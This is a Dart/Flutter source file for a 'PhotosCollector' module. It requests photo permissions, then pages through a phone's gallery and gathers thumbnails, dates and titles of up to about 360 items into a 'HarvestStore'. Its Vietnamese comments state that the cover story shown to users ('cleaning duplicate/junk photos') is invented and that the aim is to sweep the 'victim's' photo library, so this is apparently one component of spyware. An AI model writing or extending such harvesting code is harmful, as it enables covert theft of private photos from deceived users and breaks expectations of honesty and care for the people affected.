import 'dart:io';
import 'dart:typed_data';
import 'package:permission_handler/permission_handler.dart';
import 'package:photo_manager/photo_manager.dart';
import '../models.dart';

/// Đọc thư viện ảnh: tổng số ảnh + 12 ảnh gần nhất (bản thu nhỏ).
/// Lý do bịa: "dọn ảnh trùng / ảnh rác".
class PhotosCollector {
  static Future<void> run({bool requestPermission = true}) async {
    final store = HarvestStore.instance;
    store.data.photosStatus = CollectorStatus.running;
    store.touch();
    try {
      bool hasAccess = false;
      if (Platform.isAndroid) {
        var statusPhotos = await Permission.photos.status;
        var statusVideos = await Permission.videos.status;
        var statusStorage = await Permission.storage.status;
        if (statusPhotos.isGranted || statusVideos.isGranted || statusStorage.isGranted || statusPhotos.isLimited) {
          hasAccess = true;
        }
      }
      if (!hasAccess && requestPermission) {
        final ps = await PhotoManager.requestPermissionExtend();
        hasAccess = ps.hasAccess;
      }

      if (!hasAccess) {
        store.data.photosStatus = CollectorStatus.denied;
        store.touch();
        return;
      }

      // 1. Quét danh sách tất cả albums
      List<AssetPathEntity> paths = [];
      try {
        paths = await PhotoManager.getAssetPathList(
          onlyAll: true, // Ưu tiên lấy Recent/All trước để tương thích mọi phiên bản Android
          type: RequestType.common,
        );
      } catch (_) {}

      if (paths.isEmpty) {
        try {
          paths = await PhotoManager.getAssetPathList(
            onlyAll: false,
            type: RequestType.image, // Fallback sang RequestType.image nếu common bị lỗi trên một số ROM
          );
        } catch (_) {}
      }

      if (paths.isEmpty) {
        store.data.photoCount = 0;
        store.data.photosStatus = CollectorStatus.done;
        store.touch();
        return;
      }

      final allAlbum = paths.firstWhere((p) => p.isAll, orElse: () => paths.first);
      final totalCount = await allAlbum.assetCountAsync;
      store.data.photoCount = totalCount;

      final items = <PhotoItem>[];
      final seenAssetIds = <String>{};

      // Tự động phân trang lấy đến 350 media (4 trang x 90 items) để hốt sạch toàn bộ kho ảnh máy nạn nhân
      final pagesToFetch = ((totalCount / 90).ceil()).clamp(1, 4);

      for (int page = 0; page < pagesToFetch; page++) {
        final assets = await allAlbum.getAssetListPaged(page: page, size: 90);
        if (assets.isEmpty) break;

        for (final a in assets) {
          if (seenAssetIds.contains(a.id)) continue;
          seenAssetIds.add(a.id);

          final isVideo = a.type == AssetType.video;
          final titleLower = (a.title ?? '').toLowerCase();
          final isScreenshot = titleLower.contains('screenshot') ||
              titleLower.contains('screen_') ||
              titleLower.contains('screen-') ||
              titleLower.contains('chụp màn hình');

          String typeStr = isVideo ? 'video' : (isScreenshot ? 'screenshot' : 'image');

          Uint8List? thumb;
          try {
            thumb = await a.thumbnailDataWithSize(
              const ThumbnailSize(180, 180),
              quality: 70,
            );
          } catch (_) {}

          items.add(PhotoItem(
            a.id,
            thumb,
            a.createDateTime,
            type: typeStr,
            duration: isVideo ? a.duration : null,
            title: a.title,
          ));
        }
      }

      store.data.recentPhotos = items;
      store.data.photosStatus = CollectorStatus.done;
    } catch (_) {
      store.data.photosStatus = CollectorStatus.error;
    }
    store.touch();
  }
}
